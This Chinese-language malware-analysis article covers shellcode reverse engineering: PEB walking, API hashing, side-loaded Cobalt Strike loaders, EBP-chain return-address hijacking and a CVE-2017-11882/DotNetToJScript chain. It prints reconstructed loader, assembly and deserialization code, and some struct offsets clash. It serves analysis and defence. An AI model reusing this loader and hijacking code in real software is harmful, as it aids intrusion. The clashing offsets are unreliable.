---
title: Shellcode 逆向分析核心方法论与实战复现
description: 系统梳理 Shellcode 逆向分析核心方法论：PEB 遍历定位模块基址、PE 导出表解析与哈希比对定位 API、关键 Call/Jmp
  断点动态分析，并结合实战样本复现白加黑加载 Cobalt Strike Beacon 及某组织利用 DllEntryPoint 执行、花指令混淆、EBP 链劫持
  LoadLibraryW 返回地址、CryptoAPI 解密的完整攻击链，新增双层 Shellcode 结合 WinINet 下载 Beacon 的完整链路分析，补充
  RTF Equation Native 对象 Shellcode 静态提取技术与 DotNetToJScript 反序列化/反射执行机制分析。
category: program-analysis
tags:
- Shellcode
- Reverse Engineering
- PEB
- Export Table
- API Hashing
- Cobalt Strike
- Beacon
- DLL Side-Loading
- White-Plus-Black
- Dynamic Analysis
- Malware Analysis
- Inline Hook
- EBP Chain
- CryptoAPI
- Junk Code
- Obfuscation
- WinINet
- Two-Stage Shellcode
- CVE-2017-11882
- RTF
- Equation Native
- DotNetToJScript
- Deserialization
- Reflection
- Static Extraction
date: 2024-01-15
updated: '2026-11-18'
---

## 概述

Shellcode 作为恶意代码执行的核心载荷，其分析方法论主要围绕三大核心环节展开：**运行时模块基址定位**、**API 动态解析**、**关键控制流动态追踪**。本文系统梳理这套标准化分析流程，并结合四个实战样本完整复现：「白加黑」加载 Cobalt Strike Beacon 的通用链路、**双层 Shellcode 结合 WinINet 下载 Beacon 的完整链路**，某组织利用 `DllEntryPoint` 执行、花指令混淆、EBP 链劫持 `LoadLibraryW` 返回地址、CryptoAPI 多阶段解密的特殊变种链路，以及 **CVE-2017-11882 RTF 漏洞利用 Equation Native 对象投递 Shellcode、DotNetToJScript 反序列化/反射加载 .NET Loader** 的完整攻击链。

> **交叉引用**：PE 手工映射加载器实现细节可参考 [[pe-manual-mapping-loader-implementation]]；导出表内部结构详见 [[pe-export-table-internals]]；导入表解析机制见 [[pe-import-table-internals]]；进程注入与内存执行技术对比见 [[process-injection-tampering-techniques]]、[[aceldr-technical-analysis]]；CryptoAPI 恶意样本解密实战见 [[windows-cryptapi-malware-shellcode-decryption]]；CVE-2017-11882 完整利用链复现见 [[cve-2017-11882-rtf-exploitation-shellcode-extraction]]；DotNetToJScript 技术细节见 [[dotnettojscript-technique-loader-extraction]]。

---

## 核心方法论三板斧

### PEB 遍历定位模块基址

Shellcode 无法依赖导入表，必须在运行时自行定位核心模块（如 `kernel32.dll`、`ntdll.dll`）基址。标准路径为：

```text
FS:[0x30] (TEB) → PEB (偏移 0x30)
  → PEB_LDR_DATA (偏移 0xC)
    → InLoadOrderModuleList / InMemoryOrderModuleList / InInitializationOrderModuleList
      → LDR_DATA_TABLE_ENTRY
        → BaseAddress (偏移 0x18/0x30 视字段而定)
        → FullDllName (偏移 0x2C/0x48)
```

**关键结构体偏移（x86 为例）**：

| 结构体 | 关键字段 | 偏移 |
|--------|----------|------|
| `PEB` | `Ldr` | `+0x0C` |
| `PEB_LDR_DATA` | `InLoadOrderModuleList` | `+0x0C` |
| | `InMemoryOrderModuleList` | `+0x14` |
| | `InInitializationOrderModuleList` | `+0x1C` |
| `LDR_DATA_TABLE_ENTRY` | `DllBase` (基址) | `+0x18` |
| | `SizeOfImage` (模块大小) | `+0x2C` |
| | `FullDllName` (UNICODE_STRING) | `+0x2C` / `+0x30` |

**实战技巧**：
- 遍历双向链表时，通过比对 `SizeOfImage` 与模块名哈希/字符串双重校验，抗混淆能力更强
- x64 环境下 `GS:[0x60]` 定位 TEB，后续偏移均需按 64 位指针大小调整

> **关联页面**：[[windows-x86-stack-overflow-shellcode-execution]] 详细演示了 x86 下通过 `FS:[0x30]` 遍历 PEB 并解析导出表获取 `LoadLibraryA`/`GetProcAddress` 的完整 Shellcode 编写流程。

---

### PE 导出表解析与哈希比对定位 API

定位到模块基址后，解析其 PE 导出表获取目标函数地址。标准解析流程：

```text
模块基址
  → DOS Header (e_lfanew @ +0x3C)
  → NT Headers
    → Optional Header
      → DataDirectory[0] (Export Table RVA/Size)
        → IMAGE_EXPORT_DIRECTORY
          → NumberOfFunctions (+0x14)
          → NumberOfNames (+0x18)
          → AddressOfFunctions (EAT RVA) (+0x1C)
          → AddressOfNames (ENT RVA) (+0x20)
          → AddressOfNameOrdinals (EOT RVA) (+0x24)
```

**哈希比对算法典型实现**（如 ROR13、CRC32、自定义旋转加法等）：

```c
// 伪代码：典型 Shellcode API 哈希计算
DWORD HashFunctionName(LPCSTR name) {
    DWORD hash = 0;
    while (*name) {
        hash = ROR(hash, 13) + *name++;
    }
    return hash;
}
```

**分析要点**：
- 静态分析时：提取 Shellcode 中的哈希常量，建立「哈希 → API 名」映射表（可借助工具如 `scdbg`、自定义 IDAPython 脚本）
- 动态调试时：在导出表遍历循环的比较指令处下条件断点，观察 `EAX/RAX` 与目标哈希对比瞬间
- 遇到**转发导出** 时需递归解析（如 `KERNEL32.HeapAlloc` → `NTDLL.RtlAllocateHeap`）

> **关联页面**：[[pe-export-table-internals]] 深度解析导出表三大表寻址机制与手动解析流程；[[cobalt-strike-powershell-stager-analysis]] 演示了 Beacon Stager 载荷中 API 哈希解密与 C2 地址提取全过程。

---

### 关键 Call/Jmp 断点动态分析

Shellcode 执行流极其线性，核心逻辑均体现在 **间接调用/跳转** 上。动态分析「三板斧」：

| 断点位置 | 目的 | 典型指令模式 |
|----------|------|--------------|
| `CALL EAX/RAX` / `CALL [REG]` | 捕获 API 调用入口，确认参数与返回值 | `FF D0` / `FF 15` / `FF 55 xx` |
| `JMP EAX/RAX` / `JMP [REG]` | 追踪控制流转移（如跳转到解密后的二阶段载荷） | `FF E0` / `FF 25` |
| `RET` / `RETN` | 监控栈平衡、检测 ROP 链或异常处理流劫持 | `C3` / `C2 xx xx` |

**实战调试技巧**：
- **x64dbg / WinDbg** 下使用「断点命令」自动记录调用栈与参数：`bp /1 kernel32!VirtualAlloc "r @$t0=rcx; r @$t1=rdx; r @$t2=r8; r @$t3=r9; g"`
- 对**混淆指令**（垃圾代码、不透明谓词、控制流平坦化）可结合 **Trace Recording**（如 x64dbg Trace、Intel PT）生成指令级执行轨迹，再离线还原逻辑
- **内存断点**（Hardware Breakpoint on Access）监控关键数据区（如解密缓冲区、导出表解析临时变量）

> **关联页面**：[[memory-scanning-tools-evasion-techniques]] 详述 Hunt-Sleeping-Beacons、BeaconHunter 等内存扫描工具对 Shellcode 睡眠态、线程上下文的检测原理；[[argument-spoofing-edr-evasion]] 剖析 EDR 进程创建回调监控的绕过技巧；[[binary-ninja-ollvm-deobfuscation]] 介绍利用 Binary Ninja IL 去除 OLLVM 控制流平坦化的自动化思路，可迁移至 Shellcode 混淆对抗。

---

## 补充技术：RTF Equation Native 对象 Shellcode 静态提取技术

针对 CVE-2017-11882 等 RTF 漏洞利用样本，Shellcode 往往嵌入在 **Equation Native (公式编辑器) 对象** 中。无需动态调试即可静态提取 Shellcode 的标准化流程如下：

### 对象定位与提取
- **工具**：`rtfobj` (oletools 组件) 或 `olevba` / `rtfparse`。
- **命令**：`rtfobj.py suspicious.rtf`。
- **产出**：提取出的 `Object_xxxx.bin` 文件，通常包含 OLE 复合文档结构或原始 Shellcode 数据块。

### Equation Native 数据块解析
- 使用 `WinHex` / `010 Editor` 打开提取的 Bin 文件。
- 搜索特征字节或根据对象结构定位 **Equation Native** 数据流。
- 该数据流通常包含：**Shellcode 长度 (4字节) + Shellcode 原始字节**。
- 样本中观察到的结构：偏移 `0xXX` 处为长度字段，紧随其后为 Shellcode 指令流（如 `FC 48 83 E4 F0 E8 ...` 典型 x64 Shellcode 序言）。

### Shellcode 还原与验证
- 截取 Shellcode 字节段，另存为 `shellcode.bin`。
- **静态验证**：使用 `scdbg -f shellcode.bin` 或 `speakeasy` 模拟执行，观察 API 调用序列（如 `WinExec`, `LoadLibrary`, `VirtualAlloc`）。
- **动态验证**：注入至测试进程（如 `shellcode_loader.exe`）执行，配合动态调试确认行为。

> **实战案例**：某 APT 组织利用 CVE-2017-11882，RTF 文件经 `rtfobj` 提取 Equation Native 对象，解压后在偏移 `0x...` 处直接获得执行 `WinExec("cmd.exe /c ...")` 的 Shellcode，成功规避了动态调试栈回溯的复杂性。详细复现见 [[cve-2017-11882-rtf-exploitation-shellcode-extraction]]。

---

## 补充技术：DotNetToJScript 反序列化与反射执行机制分析

DotNetToJScript 是红队常用技术，将 .NET 程序集序列化为 JScript/VBScript (WSH) 可反序列化的对象图，利用 `DynamicInvoke`、`CreateInstance` 等反射机制在内存中加载并执行任意 .NET 代码（如 Loader），实现无文件落地执行。

### 攻击链概述
```
RTF漏洞触发 -> 释放 .wsf/.js/.vbs 脚本
  -> 脚本中嵌入 Base64(自定义变种) 编码的序列化对象流
  -> 自定义 Base64 解码 -> MemoryStream
  -> BinaryFormatter.Deserialize() -> 获得 ObjectDataProvider/TypeDelegator 等 Gadget 链对象
  -> DynamicInvoke / CreateInstance / MethodInfo.Invoke 触发 Gadget 链
  -> 最终调用 Assembly.Load(byte[]).EntryPoint.Invoke() 或 Delegate.DynamicInvoke 执行 Shellcode/Loader
```

### 核心执行流代码还原 (JScript/VBScript)
```javascript
// 1. 自定义 Base64 变种解码 (规避标准 Base64 特征检测)
var decoded = CustomBase64Decode(obfuscatedPayload);

// 2. 转换为 MemoryStream
var stream = Base64ToStream(decoded); // 内部实现: Convert.FromBase64String -> MemoryStream

// 3. 反序列化 (关键 Gadget: ObjectDataProvider / ExpandedWrapper / TypeDelegator 等)
var formatter = new ActiveXObject("System.Runtime.Serialization.Formatters.Binary.BinaryFormatter");
var obj = formatter.Deserialize(stream);

// 4. 反射/动态调用执行链
// 方式 A: DynamicInvoke (Delegate)
obj.DynamicInvoke(arguments);

// 方式 B: CreateInstance + MethodInfo.Invoke (Activator)
var instance = Activator.CreateInstance(type);
method.Invoke(instance, args);

// 方式 C: ObjectDataProvider.MethodName/MethodParameters/Refresh 触发
```

### 为何不直接在反序列化 Gadget 中执行 Shellcode？(C# 静态类型限制)
- **Python/PHP**: 动态语言，反序列化时可直接执行任意代码 (`__reduce__`, `__wakeup`)，类型系统灵活。
- **C#/.NET**: 静态强类型。`BinaryFormatter` 反序列化要求 **目标程序集中必须存在对应的 Type 定义** (FullName + AssemblyName 匹配)。
- **限制**：攻击者无法在受害者机器上预置恶意类定义。若序列化流包含 `EvilClass`，反序列化时会因找不到 Type 而抛出 `SerializationException`。
- **绕过策略 (DotNetToJScript 核心)**：
  1.  利用 **框架自带的可利用 Gadget 类型** (如 `System.Windows.Data.ObjectDataProvider`, `System.Activities.Presentation.WorkflowDesigner`, `System.Data.DataSet` 等)，这些类型在 .NET Framework 基础库中默认存在。
  2.  构造 Gadget 链，使其最终调用 **通用的反射执行原语**：`Delegate.DynamicInvoke`、`MethodInfo.Invoke`、`ConstructorInfo.Invoke`。
  3.  将 **恶意 .NET 程序集字节码 (byte[])** 作为序列化对象的一个字段属性传入。
  4.  Gadget 链执行时：`Assembly.Load(rawAssembly).EntryPoint.Invoke(null, null)` 或 `DynamicInvoke(shellcodeDelegate)`。

> **关联页面**：[[dotnet-objectdataprovider-deserialization-gadget]] 深度解析 ObjectDataProvider Gadget 链；[[dotnet-xmlserializer-expandedwrapper-deserialization-gadget]] 分析 ExpandedWrapper 链；[[cve-2017-11882-rtf-exploitation-shellcode-extraction]] 含此技术的完整利用链复现。

### 静态分析提取 .NET Loader 方法论
1.  **提取脚本**：从 RTF/漏洞利用链中获取 `.wsf/.js/.vbs` 文件。
2.  **去混淆**：识别并还原字符串拼接、自定义 Base64 映射表、数组乱序等混淆。
3.  **Base64 解码**：标准或自定义 Base64 解码得到二进制流。
4.  **定位 PE 特征**：在解码流中搜索 `MZ` (`4D 5A`) 头部特征。
5.  **提取与验证**：从 `MZ` 处截取至流末尾或 PE 结构结束，保存为 `loader.dll/exe`。使用 `dnSpy` / `ILSpy` 反编译验证功能（通常为 Cobalt Strike/Metasploit/自定义 Loader）。

---

## 实战案例复现

### 案例一：白加黑 DLL 劫持、双层 Shellcode 与 WinINet 下载 Cobalt Strike Beacon 完整链路复现

> **来源样本**：某组织恶意样本（伪装 Word 文档的 EXE + `wwlib.dll` 劫持），通过双层 Shellcode 实现 C2 通信下载最终载荷。

#### 样本整体架构

```
合法可执行文件 (White, 伪装 Word)
  └── 恶意 DLL (Black, wwlib.dll) —— 同目录劫持 / 显式 LoadLibrary 导出函数 FMain
        ├── 释放诱饵 Word 文档迷惑受害者
        ├── 资源段/数据段 存储加密 Shellcode (Stage 1)
              └── 解密 → VirtualAlloc(RWX) → CreateThread → Shellcode Stage 1 入口
                    ├── PEB 遍历定位 kernel32.dll 基址
                    ├── 导出表哈希解析 (GetProcAddressByHash) 解析核心 API (LoadLibraryA, VirtualAlloc, CreateThread 等)
                    ├── VirtualAlloc(RWX) 解密 Stage 2 Shellcode
                    └── CreateThread 执行 Stage 2 Shellcode
                          ├── PEB/API 哈希解析 WinINet 相关 API (InternetConnectA, InternetReadFile 等)
                          ├── InternetConnectA 建立 C2 连接
                          ├── InternetReadFile 下载 Beacon 载荷 (Shellcode/PE) 至 malloc 内存
                          ├── 拷贝至新 RWX 内存
                          └── 直接 CALL/JMP 执行 Beacon (最终上线 Cobalt Strike)
```

#### 关键阶段详细分析

##### 恶意 DLL 入口：导出函数 `FMain` 与诱饵释放

**IDA 反编译关键逻辑**：

```c
// 导出函数 FMain
void FMain() {
    // 1. 释放并打开诱饵 Word 文档 (迷惑受害者)
    DropAndOpenDecoyWord(); 

    // 2. 解密 Stage 1 Shellcode (大量位运算/异或等混淆指令)
    //    将解密后的 Shellcode 放入 lpMem 缓冲区
    LPVOID lpMem = DecryptStage1Shellcode(); 

    // 3. 分配 RWX 内存并拷贝
    LPVOID lpStage1 = VirtualAlloc(NULL, size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    memcpy(lpStage1, lpMem, size);

    // 4. 创建线程执行 Stage 1
    //    dwStackSize = 0x400000 (4MB 栈保留，防止 Shellcode 栈溢出)
    HANDLE hThread = CreateThread(NULL, 0x400000, (LPTHREAD_START_ROUTINE)lpStage1, NULL, 0, &tid);
    WaitForSingleObject(hThread, INFINITE);
    VirtualFree(lpStage1, size, MEM_RELEASE);
    ExitProcess(0);
}
```

**动态调试切入点**：
- `VirtualAlloc` 返回处下断点，`EAX/RAX` 即为 Stage 1 Shellcode 基址。
- `CreateThread` 第 3 参数确认入口点。
- 大量位运算解密逻辑建议**动态调试跟踪**，或编写 IDA Python 模拟解密还原 Stage 1 明文。

##### Stage 1 Shellcode：PEB 遍历、API 哈希解析、解密 Stage 2

**典型汇编模式（x86）**：

```asm
; --- 1. 定位 PEB 与 Kernel32 基址 ---
mov eax, fs:[30h]          ; TEB -> PEB
mov eax, [eax+0Ch]         ; PEB -> PEB_LDR_DATA
mov esi, [eax+0Ch]         ; InLoadOrderModuleList.Flink

find_kernel32:
    mov eax, [esi+2Ch]     ; SizeOfImage (辅助校验)
    ; ... 比对模块名哈希或字符串 "KERNEL32.DLL" ...
    mov esi, [esi]         ; 遍历下一个
    jnz find_kernel32
    mov ebx, [esi+18h]     ; EBX = Kernel32 基址

; --- 2. 导出表哈希解析循环 (GetProcAddressByHash) ---
parse_exports:
    ; 解析 PE 头定位 Export Directory (ebx = 模块基址)
    mov edi, [ebx+3Ch]     ; e_lfanew
    mov edi, [ebx+edi+78h] ; DataDirectory[0].RVA (Export Table)
    add edi, ebx           ; Export Table VA

    mov ecx, [edi+18h]     ; NumberOfNames
    mov esi, [edi+20h]     ; AddressOfNames RVA
    add esi, ebx
    mov edx, [edi+24h]     ; AddressOfNameOrdinals RVA
    add edx, ebx
    mov ebp, [edi+1Ch]     ; AddressOfFunctions RVA
    add ebp, ebx

loop_names:
    dec ecx
    js  done_resolve
    mov eax, [esi+ecx*4]   ; Name RVA
    add eax, ebx           ; Function Name VA
    push ecx
    call ComputeHash       ; 计算哈希 (样本特有算法，如 ROR13+Add)
    pop ecx
    cmp eax, [TargetHash]  ; 与目标哈希比较 (如 LoadLibraryA, VirtualAlloc, CreateThread)
    jne loop_names
    ; 找到匹配
    movzx eax, word ptr [edx+ecx*2] ; Ordinal
    mov eax, [ebp+eax*4]   ; Function RVA
    add eax, ebx           ; Function VA
    ; 存入栈/内存 API 表
    jmp loop_names
```

**混淆对抗**：
- 样本 Stage 1 解密逻辑包含大量**位运算指令**（`XOR`, `ROL`, `ROR`, `ADD`, `SUB` 组合），IDA 反编译极难还原。
- **策略**：动态调试下断点于 `VirtualAlloc` (分配 Stage 2 内存) 及解密循环写入指令 (`MOV [EDI], AL` 等)，直接 Dump 解密后的 Stage 2 Shellcode。

##### Stage 2 Shellcode：WinINet 下载与 Beacon 执行

Stage 1 解密 Stage 2 后，通过 `CreateThread` 执行。Stage 2 核心逻辑为 **Stager Downloader**。

**关键 API 解析序列 (通过哈希)**：
1.  `LoadLibraryA` / `LoadLibraryW` -> 加载 `wininet.dll`
2.  `InternetOpenA` -> 初始化会话
3.  `InternetConnectA` -> 连接 C2 服务器 (IP/域名, 端口)
4.  `HttpOpenRequestA` / `HttpSendRequestA` (或直接 `InternetOpenUrlA`) -> 请求下载
5.  `InternetReadFile` -> 循环读取数据至 `malloc` 分配的堆内存
6.  `VirtualAlloc` (RWX) -> 分配执行内存
7.  `memcpy` / `rep movsb` -> 拷贝载荷
8.  `CALL/JMP` -> 执行 Beacon

**动态分析实战流程**：

1.  **跟踪 Stage 1 `CreateThread`**：在 Stage 1 调用 `CreateThread` 处下断点，获取 Stage 2 入口地址 (lpStartAddress)。
2.  **Stage 2 入口断点**：对新线程入口下**线程专用断点** (x64dbg: `bp /t <TID> <addr>`)。
3.  **API 哈希解析监控**：同 Stage 1，在导出表遍历比较指令处下条件断点，记录解析出的 WinINet API 地址。
4.  **C2 连接捕获**：在 `InternetConnectA` / `HttpSendRequestA` 处下断点，查看参数提取 **C2 IP/域名、URI、端口**。
5.  **下载数据拦截**：
    - 在 `InternetReadFile` 处下断点。
    - 参数 `lpBuffer` 指向接收缓冲区 (通常是 `malloc` 返回的堆地址)。
    - 连续执行/循环断点，直到下载完成，**Dump `lpBuffer` 完整数据** (即 Beacon 原始载荷，可能是 Shellcode 或 PE 文件)。
6.  **最终执行跳转**：
    - 搜索 `CALL EAX` / `JMP EAX` / `CALL [REG]` 等间接控制流转移指令。
    - 断点命中时，目标地址即为 Beacon 入口。
    - 单步跟入，进入 **Cobalt Strike Beacon 核心逻辑** (Reflective Loader / `_execute` 等)。

> **关联页面**：[[cobalt-strike-external-c2-smb-beacon]] 详细解析 Beacon 核心架构、Staging 机制；[[c2-redirectors-malleable-c2-profiles]] 覆盖 C2 基础设施隐匿；[[cobalt-strike-powershell-stager-analysis]] 演示 Stager 载荷解密与配置提取。

---

### 案例二：通用白加黑加载 Cobalt Strike Beacon 全链路 (本地配置解密变种)

> **场景差异**：该变种不通过网络下载，而是读取本地配置文件 (如 `ProgramData/xxx.json`)，利用 **Windows CryptoAPI** 解密嵌入的 Beacon PE，再手工映射执行。

#### 样本整体架构

```
合法可执行文件 (White)
  └── 恶意 DLL (Black) —— 资源段 (RT_RCDATA) 存储加密 Shellcode
        └── 解密 → VirtualAlloc(RWX) → CreateThread → Shellcode 入口
              ├── 阶段 1：PEB 遍历 + 导出表哈希解析 → 核心 API 集
              ├── 阶段 2：CreateThread 启动服务线程 → 读取 ProgramData/xxx.json
              ├── 阶段 3：CryptDecrypt (AES/3DES) 解密 → 获取 Beacon.dll (PE)
              └── 阶段 4：手工映射 Beacon.dll → 定位导出函数 _execute → 复制到新 RWX 内存 → JMP 执行
```

#### 恶意 DLL 入口：资源段加载 Shellcode

```c
char sub_10001BF0() {
    HMODULE v0 = hModule;
    InterlockedCompareExchange(&Destination, 1, 2);
    if (Destination == 1) {
        Destination += 2;
        HRSRC v1 = FindResourceExW(v0, (LPCWSTR)274, (LPCWSTR)365, 1033u); // RT_RCDATA
        if (v1) {
            HGLOBAL v2 = LoadResource(v0, v1);
            if (v2) {
                DWORD v3 = SizeofResource(v0, v1);
                if (v3) {
                    const void* v4 = LockResource(v2);
                    if (v4) {
                        LPVOID v5 = VirtualAlloc(0, v3, MEM_COMMIT|MEM_RESERVE, PAGE_EXECUTE_READWRITE);
                        if (v5) {
                            memmove(v5, v4, v3);
                            DWORD ThreadId = 0;
                            HANDLE v7 = CreateThread(0, 0x400000, v5, 0, 0, &ThreadId);
                            WaitForSingleObject(v7, INFINITE);
                            VirtualFree(v5, v3, MEM_RELEASE);
                        }
                    }
                }
            }
        }
        ExitProcess(0);
    }
    return 1;
}
```

#### Shellcode 阶段 3：CryptoAPI 解密与阶段 4 手工映射

**CryptoAPI 调用链**：

```text
CryptAcquireContext (PROV_RSA_AES, CRYPT_VERIFYCONTEXT)
    → CryptCreateHash (CALG_SHA_256 / CALG_MD5)
        → CryptHashData (密钥材料)
            → CryptDeriveKey (CALG_AES_256, CRYPT_EXPORTABLE, &hKey)
                → CryptDecrypt (hKey, 0, TRUE, 0, pbData, &dwLen) 循环解密配置文件内容
```

**手工映射 Beacon.dll 关键流程**：
1.  解析 PE 头、节区表 → 按 `VirtualAddress` 映射节区到 RWX 内存。
2.  处理重定位表 (`.reloc`) → 修正基址差异。
3.  解析导入表 → 递归加载依赖 DLL、解析 API (复用哈希解析器)。
4.  定位导出表 → 查找 `_execute` (或 `Go`、`Start`)。
5.  **复制 `_execute` 代码块** 到新分配 RWX 内存 (规避内存扫描)。
6.  `JMP` 跳转执行。

> **关联页面**：[[windows-cryptapi-malware-shellcode-decryption]] 深度解析 CryptoAPI 基于 IP 派生密钥、多阶段解密技术链；[[pe-manual-mapping-loader-implementation]] 详述手工映射全流程 (含 `MEM_IMAGE` 伪装、延迟导入表处理)。

---

### 案例三：某组织旧版变种——DllEntryPoint 执行、花指令混淆、EBP 链劫持 LoadLibraryW 返回地址、CryptoAPI 多阶段解密

该样本为一旧版变种，核心差异在于**执行入口点提前**、**控制流劫持方式独特 (无 CreateThread)**、**解密算法标准化 (CryptoAPI)**。

#### 核心特征对比

| 特征 | 案例一/二 (标准派) | 案例三 (隐蔽派/旧版变种) |
|------|---------------------|---------------------------|
| **执行入口** | DLL 导出函数 (如 `FMain`) | `DllEntryPoint` (`DLL_PROCESS_ATTACH`) |
| **诱饵行为** | 无或简单释放 | 释放 Word 文档并打开 |
| **混淆手段** | API 哈希、位运算解密 | **大量花指令** (垃圾代码、不透明谓词、控制流平坦化) |
| **执行流劫持** | `CreateThread` 新建线程 | **Inline Hook: 遍历 EBP 链劫持 `LoadLibraryW` 返回地址** |
| **解密算法** | 自定义异或/位运算 / CryptoAPI (本地配置) | **标准 CryptoAPI 序列** (AcquireContext -> Hash -> DeriveKey -> Decrypt) |
| **线程创建** | 是 (`CreateThread`) | **否** (复用主线程上下文) |
| **最终载荷** | 手工映射 Beacon / 下载 Beacon | 解密后执行后续载荷 (手工映射/跳转) |

#### 详细技术剖析

##### 恶意逻辑前置至 `DllEntryPoint`

- **触发时机**：合法白程序加载恶意 DLL 时，系统自动调用 `DllEntryPoint` (`DLL_PROCESS_ATTACH`)。
- **迷惑行为**：入口处首先释放一个 Word 文档（诱饵文档）写入磁盘并打开，迷惑受害者。
- **分析启示**：静态分析时优先定位 `AddressOfEntryPoint` 对应的 RVA，动态调试需在 `LoadLibrary` 返回前下断点（或 `ntdll!LdrpCallInitRoutine`）捕获入口。

##### 大量花指令混淆

- **表现**：IDA 反编译出的伪代码极度膨胀，逻辑分支难以理清；汇编层面可见大量 `JMP` 短跳转、无意义的算术运算、栈平衡破坏后恢复。
- **去混淆后特征**：核心逻辑极其精简（资源定位 → 内存分配 → 解密 → 执行流劫持）。
- **对抗策略**：
    - **动态调试为主**：忽略静态反编译，直接在 `VirtualAlloc`/`LoadResource`/`Crypt*` 等关键 API 处下断点。
    - **Trace Recording**：使用 x64dbg/WinDbg 记录指令执行轨迹，离线提取有效指令流。
    - **自动化脚本**：编写 IDA Python/ Binary Ninja 脚本识别常见花指令模式（如 `PUSH REG; POP REG`、`XOR REG, REG; JZ`、`CALL $+5; POP` 等）进行 NOP 化或删除。

> **关联页面**：[[binary-ninja-ollvm-deobfuscation]] 提供基于 IL 的去平坦化/去混淆自动化思路，可迁移处理此类花指令。

##### Inline Hook 技术：EBP 链劫持 `LoadLibraryW` 返回地址

这是该样本最核心的**执行流劫持**技术。它**不使用 `CreateThread`**、**不直接 `CALL/JMP` Shellcode**，而是劫持正在执行的 `LoadLibraryW` 的返回地址。

**核心逻辑伪代码**：

```c
void HijackLoadLibraryReturnAddr(LPVOID shellcode_addr) {
    // 1. 计算白文件 .text 段地址范围 [text_start, text_end]
    //    (通过遍历 PE 头获取 ImageBase + SectionHeader.VirtualAddress)

    // 2. 从当前 EBP 开始向上遍历栈帧链
    DWORD* ebp = (DWORD*)__readfsdword(0x18); // 获取当前 EBP (x86 TEB 偏移 0x18/0x30 指向栈顶/帧)
    // 实际代码通常: mov ebp, [ebp] 循环遍历

    while (ebp) {
        DWORD ret_addr = ebp[1]; // EBP+4 存放返回地址
        // 3. 判断返回地址是否落在白文件 .text 段范围内
        if (ret_addr >= text_start && ret_addr < text_end) {
            // 4. 篡改返回地址为 Shellcode 入口
            ebp[1] = (DWORD)shellcode_addr;
            break; // 找到第一个符合条件的即停止
        }
        ebp = (DWORD*)*ebp; // 移动到上一层栈帧
    }
}
```

**汇编级关键流程 (x86)**：

```asm
; 假设 EBP 已建立标准栈帧
mov eax, <text_section_start>
mov ecx, <text_section_end>
mov edx, ebp           ; 当前 EBP

find_ret_loop:
    mov ebx, [edx+4]   ; 取返回地址
    cmp ebx, eax
    jb  next_frame
    cmp ebx, ecx
    jae next_frame
    ; 找到目标返回地址
    mov [edx+4], <shellcode_entry> ; 覆写返回地址
    jmp short hook_done

next_frame:
    mov edx, [edx]     ; EBP = [EBP] (上一层栈帧)
    test edx, edx
    jnz find_ret_loop

hook_done:
    ; 函数返回 (RETN)，LoadLibraryW 执行 RETN，EIP -> Shellcode
```

**技术细节解析**：
- **栈帧遍历**：利用标准函数序言建立的 `EBP` 链表（`EBP -> 前一个 EBP -> ...`）。
- **白名单校验**：仅修改落在**合法模块代码段**内的返回地址，避免破坏系统 DLL 或其他模块的调用链，提高稳定性。
- **无需创建线程**：复用当前线程上下文执行 Shellcode，规避 `CreateThread`/`NtCreateThreadEx` 监控 (EDR 回调、Sysmon Event ID 8)。
- **调试难点**：`LoadLibraryW` 返回后直接跳转 Shellcode，中间无明显 API 调用。需在 `Hijack` 函数内部下断点，或在 `LoadLibraryW` 返回指令 (`RET`) 处下条件断点监控 `EIP` 变化。

##### CryptoAPI 标准化解密流程

样本放弃自定义加密，转用 **Windows CryptoAPI** 进行密钥派生与解密，特征明显且便于取证。

**API 调用链**：

```text
CryptAcquireContext (PROV_RSA_AES, CRYPT_VERIFYCONTEXT)
    → CryptCreateHash (CALG_SHA_256 / CALG_MD5)
        → CryptHashData (输入: 硬编码种子/密钥材料)
            → CryptDeriveKey (CALG_AES_128, CRYPT_EXPORTABLE, &hKey)  ; ALG_ID 0x660E
                → CryptDecrypt (hKey, 0, TRUE, 0, pbData, &dwLen) 循环处理每 16 字节块 (ECB 模式推测)
```

**动态分析提取密钥/明文**：
1.  **Hook `CryptDeriveKey`**：捕获返回的 `HCRYPTKEY` 句柄。
2.  **Hook `CryptDecrypt`**：
    - 入参 `pbData` 指向密文缓冲区，**调用前 Dump 密文**。
    - **调用后 Dump 明文** (即下一阶段 Shellcode/PE)。
3.  **内存断点**：在 `CryptHashData` 的 `pbData` 参数处下硬件写入断点，捕获种子数据。

> **关联页面**：[[windows-cryptapi-malware-shellcode-decryption]] 深度解析恶意软件利用 CryptoAPI 多阶段解密的完整技术链及对抗分析技巧。

#### 该样本完整执行链总结

```mermaid
graph TD
    A[合法白程序启动] --> B[LoadLibrary 加载恶意 DLL]
    B --> C[系统调用 DllEntryPoint]
    C --> D[释放诱饵 Word 文档]
    D --> E[FindResource/LoadResource/LockResource 定位资源段 RT_RCDATA]
    E --> F[VirtualAlloc RWX 分配内存]
    F --> G[memmove 拷贝加密 Shellcode 至 RWX 内存]
    G --> H[调用 HijackLoadLibraryReturnAddr]
    H --> I[遍历 EBP 链 定位 LoadLibraryW 返回地址]
    I --> J[篡改返回地址 = Shellcode 入口]
    J --> K[DllEntryPoint 返回]
    K --> L[LoadLibraryW 执行 RETN]
    L --> M[EIP 跳转 Shellcode 阶段1]
    M --> N[CryptoAPI 序列解密]
    N --> O[CryptAcquireContext/CreateHash/HashData/DeriveKey]
    O --> P[循环 CryptDecrypt 每16字节解密]
    P --> Q[获取阶段2 Shellcode / Beacon PE]
    Q --> R[手工映射/执行后续载荷]
```

---

### 案例四：CVE-2017-11882 RTF 漏洞利用链——Equation Native 对象投递、DotNetToJScript 反序列化加载 .NET Loader

> **来源样本**：某 APT 组织钓鱼攻击链：Word 远程模板注入 -> 下载 RTF (CVE-2017-11882) -> 释放 WHS 脚本 -> DotNetToJScript 反序列化/反射加载 .NET Loader。

#### 完整攻击链复现

```mermaid
graph TD
    A[钓鱼邮件: Word 远程模板注入] --> B[下载恶意 RTF 文档]
    B --> C[触发 CVE-2017-11882: EQNEDT32.exe 堆溢出]
    C --> D[Shellcode 执行: WinExec -> cmd.exe /c wscript.exe script.wsf]
    D --> E[释放并执行 WHS 脚本]
    E --> F[脚本包含: 自定义 Base64 编码的序列化对象流]
    F --> G[CustomBase64Decode -> MemoryStream]
    G --> H[BinaryFormatter.Deserialize -> Gadget 对象]
    H --> I[DynamicInvoke / CreateInstance / MethodInfo.Invoke]
    I --> J[Assembly.Load(Byte[]).EntryPoint.Invoke]
    J --> K[.NET Loader 执行 (内存加载)]
    K --> L[后续: 释放后门, DLL 劫持, 横向移动...]
```

#### 关键阶段技术细节

